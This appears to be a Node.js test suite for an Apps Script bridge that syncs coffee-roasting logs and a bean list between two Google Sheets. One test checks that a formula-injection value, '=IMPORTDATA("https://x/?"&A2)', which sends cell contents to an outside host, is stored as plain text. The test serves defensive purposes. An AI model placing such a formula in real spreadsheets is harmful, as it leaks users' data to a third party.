// Apps Script bridge with two spreadsheets: the bean list (another account's file, shared
// with this account as Viewer: read only) and the log (this account's own file: RoastLog).
import test from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { fileURLToPath } from 'node:url';
import path from 'node:path';
import vm from 'node:vm';
import crypto from 'node:crypto';

import { postToBridge } from '../src/sync.js';

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..', '..');
const SECRET = 'two-sheet-secret-0123456789abcdef0123';
const bytes = (buf) => Array.from(buf).map((b) => (b > 127 ? b - 256 : b));

function makeSpreadsheet(name, tabs, readOnly = false) {
  const deny = () => { throw new Error('您沒有編輯這個範圍的權限'); };
  const sheets = new Map();
  const makeTab = (tab, rows = []) => ({
    getName: () => tab,
    getDataRange: () => ({ getValues: () => rows }),
    appendRow: (r) => (readOnly ? deny() : rows.push([...r])),
    setFrozenRows: () => {},
    getLastColumn: () => (rows.length ? rows[0].length : 0),
    getRange: (row, col, nr, nc) => ({
      getValues: () => [rows[row - 1].slice(col - 1, col - 1 + nc)],
      setValues: (vals) => { if (readOnly) deny(); for (let j = 0; j < nc; j++) rows[row - 1][col - 1 + j] = vals[0][j]; }
    }),
    _rows: rows
  });
  for (const [tab, rows] of Object.entries(tabs)) sheets.set(tab, makeTab(tab, rows));
  return {
    getName: () => name,
    getSheetByName: (n) => sheets.get(n) || null,
    getSheets: () => Array.from(sheets.values()),
    insertSheet: (n) => { if (readOnly) deny(); const s = makeTab(n); sheets.set(n, s); return s; },
    _sheets: sheets
  };
}

function bridge(props, { logReadOnly = false, logTabs = {} } = {}) {
  const files = new Map();
  const folder = {
    getName: () => 'EL600',
    getUrl: () => 'https://drive.google.com/drive/folders/EL600',
    getFoldersByName: () => ({ hasNext: () => false }),
    createFolder: () => folder,
    getFilesByName: () => ({ hasNext: () => false }),
    createFile: (n, c) => { const f = { getBlob: () => ({ getDataAsString: () => String(c) }), setTrashed: () => files.delete(n) }; files.set(n, f); return f; }
  };
  const books = {
    BEAN: makeSpreadsheet('A 的豆單', { 最新豆: [['編號', '品名', '剩餘克數'], ['ETH-01', '耶加雪菲', 1500]] }),
    LOG: makeSpreadsheet('B 的烘焙紀錄', logTabs, logReadOnly)
  };
  const ctx = vm.createContext({
    PropertiesService: { getScriptProperties: () => ({ getProperty: (k) => props[k] || '' }) },
    DriveApp: { getFolderById: () => folder },
    SpreadsheetApp: {
      openById: (id) => {
        if (!books[id]) throw new Error(`no spreadsheet ${id}`);
        return books[id];
      }
    },
    LockService: { getScriptLock: () => ({ waitLock: () => {}, releaseLock: () => {} }) },
    MimeType: { PLAIN_TEXT: 'text/plain' },
    ContentService: { MimeType: { JSON: 'application/json' }, createTextOutput: (t) => ({ setMimeType: () => ({ getContent: () => t }) }) },
    Utilities: {
      DigestAlgorithm: { SHA_256: 'sha256' },
      Charset: { UTF_8: 'utf8' },
      computeDigest: (_a, s) => bytes(crypto.createHash('sha256').update(s, 'utf8').digest()),
      computeHmacSha256Signature: (m, k) => bytes(crypto.createHmac('sha256', k).update(m, 'utf8').digest()),
      formatDate: () => '20261218-090000'
    }
  });
  vm.runInContext(readFileSync(path.join(ROOT, 'apps-script', 'Code.gs'), 'utf8'), ctx);
  const fetch = async (_u, o) => ({ ok: true, status: 200, text: async () => ctx.doPost({ postData: { contents: o.body } }).getContent() });
  const call = (action, payload = {}) => postToBridge({ url: 'https://script.google.com/macros/s/mock/exec', secret: SECRET }, action, payload, fetch);
  return { call, books };
}

const PROPS = { SECRET, FOLDER_ID: 'F', BEAN_SHEET_ID: 'BEAN', LOG_SHEET_ID: 'LOG' };
const ROW = { session_id: 'S1', batch: 1, roast_date: '2026-12-18', bean_id: 'ETH-01', bean_name: '耶加雪菲', in_g: 400, crack_s: 480, drop_s: 600 };

test('bean list read from the Viewer-shared sheet; RoastLog written only to the own log sheet', async () => {
  const { call, books } = bridge(PROPS);
  const ping = await call('ping');
  assert.equal(ping.bean_sheet_name, 'A 的豆單');
  assert.equal(ping.log_sheet_name, 'B 的烘焙紀錄');
  assert.equal(ping.bean_count, 1);
  const cat = await call('catalog');
  assert.equal(cat.beans[0].name, '耶加雪菲');
  const up = await call('upload', { session_id: 'S1', files: { 'session.json': '{}\n' }, summary_rows: [ROW] });
  assert.equal(up.rows_appended, 1);
  assert.equal(books.LOG._sheets.get('RoastLog')._rows.length, 2, 'header + row in the log sheet');
  assert.deepEqual([...books.BEAN._sheets.keys()], ['最新豆'], 'bean sheet untouched');
  assert.equal(books.BEAN._sheets.get('最新豆')._rows.length, 2);
});

test('a log sheet this account can only view is refused by the connection test, with or without RoastLog', async () => {
  await assert.rejects(() => bridge(PROPS, { logReadOnly: true }).call('ping'), /紀錄試算表無法寫入/);
  const header = [['session_id', 'batch', 'roast_date']];
  await assert.rejects(() => bridge(PROPS, { logReadOnly: true, logTabs: { RoastLog: header } }).call('ping'), /紀錄試算表無法寫入/);
  const ok = bridge(PROPS, { logTabs: { RoastLog: [['session_id', 'batch', 'roast_date']] } });
  assert.equal((await ok.call('ping')).ok, true, 'a writable sheet passes');
  assert.equal(ok.books.LOG._sheets.get('RoastLog')._rows[0][0], 'session_id', 'the probe write leaves the header as it was');
});

test('missing log sheet setting is refused; one-sheet setups keep working; same tab twice is refused', async () => {
  await assert.rejects(() => bridge({ SECRET, FOLDER_ID: 'F', BEAN_SHEET_ID: 'BEAN' }).call('ping'), /LOG_SHEET_ID/);
  const legacy = bridge({ SECRET, FOLDER_ID: 'F', SHEET_ID: 'BEAN' });
  assert.equal((await legacy.call('ping')).bean_count, 1);
  await legacy.call('upload', { session_id: 'S2', files: { 'session.json': '{}\n' }, summary_rows: [{ ...ROW, session_id: 'S2' }] });
  assert.ok(legacy.books.BEAN._sheets.get('RoastLog'), 'one sheet: RoastLog is a tab next to 最新豆');
  await assert.rejects(() => bridge({ ...PROPS, LOG_SHEET_ID: 'BEAN', LOG_TAB: '最新豆' }).call('ping'), /不能是同一個頁籤/);
});

test('RoastLog: text that looks like a formula is written as text; numbers stay numbers', async () => {
  const { call, books } = bridge(PROPS);
  await call('upload', { session_id: 'S9', files: {}, summary_rows: [{ ...ROW, session_id: 'S9', bean_name: '=IMPORTDATA("https://x/?"&A2)', bean_id: '+1', drop_c: -1.5 }] });
  const [hdr, row] = books.LOG._sheets.get('RoastLog')._rows;
  assert.equal(row[hdr.indexOf('bean_name')], '\'=IMPORTDATA("https://x/?"&A2)');
  assert.equal(row[hdr.indexOf('bean_id')], "'+1");
  assert.equal(row[hdr.indexOf('drop_c')], -1.5);
  assert.equal(row[0], 'S9', 'session id column is the cleaned id');
});

test('retry after a run that stopped half way: no duplicate rows, no duplicate files', async () => {
  const { call, books } = bridge(PROPS);
  const log = () => books.LOG._sheets.get('RoastLog')._rows;
  // First run wrote batch 1 and stopped before the receipt (simulated: row already there).
  await call('ping');
  log().push(['S5', 1, '2026-12-18']);
  const up = await call('upload', { session_id: 'S5', files: { 'session.json': '{}\n', '_receipt.txt': 'forged\n' }, summary_rows: [{ ...ROW, session_id: 'S5', batch: 1 }, { ...ROW, session_id: 'S5', batch: 2 }] });
  assert.equal(up.ok, true);
  assert.deepEqual(log().slice(1).map((r) => `${r[0]}#${r[1]}`), ['S5#1', 'S5#2'], 'batch 1 not appended twice');
  assert.ok(!up.files_written || !up.files_written.includes('_receipt.txt'), 'a payload cannot write the receipt');
});

test('bean list tab missing: a clear error, never another tab', async () => {
  await assert.rejects(() => bridge({ ...PROPS, BEAN_TAB: '不存在' }).call('catalog'), /找不到頁籤「不存在」/);
});

test('bean list: country + name + process columns; the list shows the short form; ids survive a new row on top', () => {
  const ctx = vm.createContext({});
  vm.runInContext(readFileSync(path.join(ROOT, 'apps-script', 'Code.gs'), 'utf8'), ctx);
  const HEAD = ['日期', '進貨價KG', '生豆價166G', '親友', '試算', 'count', '國家', 'Country', '產區品名', 'Name', '處理法', 'Process', 'Grade', '風味'];
  const A = ['2026/11/02', 620, 103, 120, 1, 3, '衣索比亞', 'Ethiopia', '古吉 夏奇索', 'Guji Shakiso', '水洗', 'Washed', 'G1', '柑橘、茉莉'];
  const B = ['2026/11/20', 540, 90, 110, 1, 2, '哥倫比亞', 'Colombia', '薇拉 粉紅波旁', 'Huila Pink Bourbon', '日曬', 'Natural', '', '莓果'];
  const read = (rows) => JSON.parse(JSON.stringify(ctx.readBeans_({ getSheetByName: () => ({ getDataRange: () => ({ getValues: () => rows }) }) }, '最新豆')));
  const beans = read([HEAD, A, B, ['', '', '', '', '', '', '', '', '', '', '', '', '', '']]);
  assert.deepEqual(beans, [
    { id: '哥倫比亞 薇拉 粉紅波旁 日曬', name: '哥倫比亞 薇拉 粉紅波旁 日曬', label: '薇拉 粉紅波旁 日曬', process: '日曬', remain: '' },
    { id: '衣索比亞 古吉 夏奇索 水洗', name: '衣索比亞 古吉 夏奇索 水洗', label: '古吉 夏奇索 水洗', process: '水洗', remain: '' }
  ], 'newest date first');
  // Prices, dates and the English columns are never taken for the name, id or stock.
  for (const b of beans) assert.ok(!/620|103|Ethiopia|Guji|2026/.test(JSON.stringify(b)));
  // A new purchase added on top, and the same bean bought again: ids stay, no duplicate entry.
  const C = ['2026/12/10', 700, 116, 130, 1, 1, '肯亞', 'Kenya', '涅里 AA', 'Nyeri AA', '水洗', 'Washed', 'AA', '黑醋栗'];
  const later = read([HEAD, C, A, A, B]);
  assert.deepEqual(later.map((b) => b.id), ['肯亞 涅里 AA 水洗', beans[0].id, beans[1].id]);
  assert.deepEqual(read([HEAD, B, A, C]).map((b) => b.id), later.map((b) => b.id), 'order comes from the date, not from the row');
  // Parts already in the name column are not written twice.
  const dup = read([['國家', '品名', '處理法'], ['肯亞', '肯亞 涅里 AA 水洗', '水洗']]);
  assert.deepEqual(dup, [{ id: '肯亞 涅里 AA 水洗', name: '肯亞 涅里 AA 水洗', label: '肯亞 涅里 AA 水洗', process: '水洗', remain: '' }]);
  // The old three-column layout is unchanged.
  assert.deepEqual(read([['編號', '品名', '剩餘克數'], ['ETH-01', '耶加雪菲', 1500]]), [{ id: 'ETH-01', name: '耶加雪菲', label: '耶加雪菲', process: '', remain: 1500 }]);

  // Only the newest 20, newest first. Dates as Date cells (what Sheets returns) and as text.
  const many = [HEAD];
  for (let i = 1; i <= 30; i++) many.push([i % 2 ? new Date(2026, 0, i) : `2026/1/${i}`, 0, 0, 0, 0, 0, '國', 'C', `豆${String(i).padStart(2, '0')}`, 'n', '水洗', 'W', '', '']);
  const top = read(many);
  assert.equal(top.length, 20);
  assert.equal(top[0].label, '豆30 水洗');
  assert.equal(top[19].label, '豆11 水洗');
  assert.equal(read(many.slice(0, 6)).length, 5, 'fewer than 20: all of them');
  // No date column: further down the sheet is newer.
  const noDate = [['品名']];
  for (let i = 1; i <= 25; i++) noDate.push([`豆${i}`]);
  const nd = read(noDate);
  assert.deepEqual([nd.length, nd[0].name, nd[19].name], [20, '豆25', '豆6']);
});
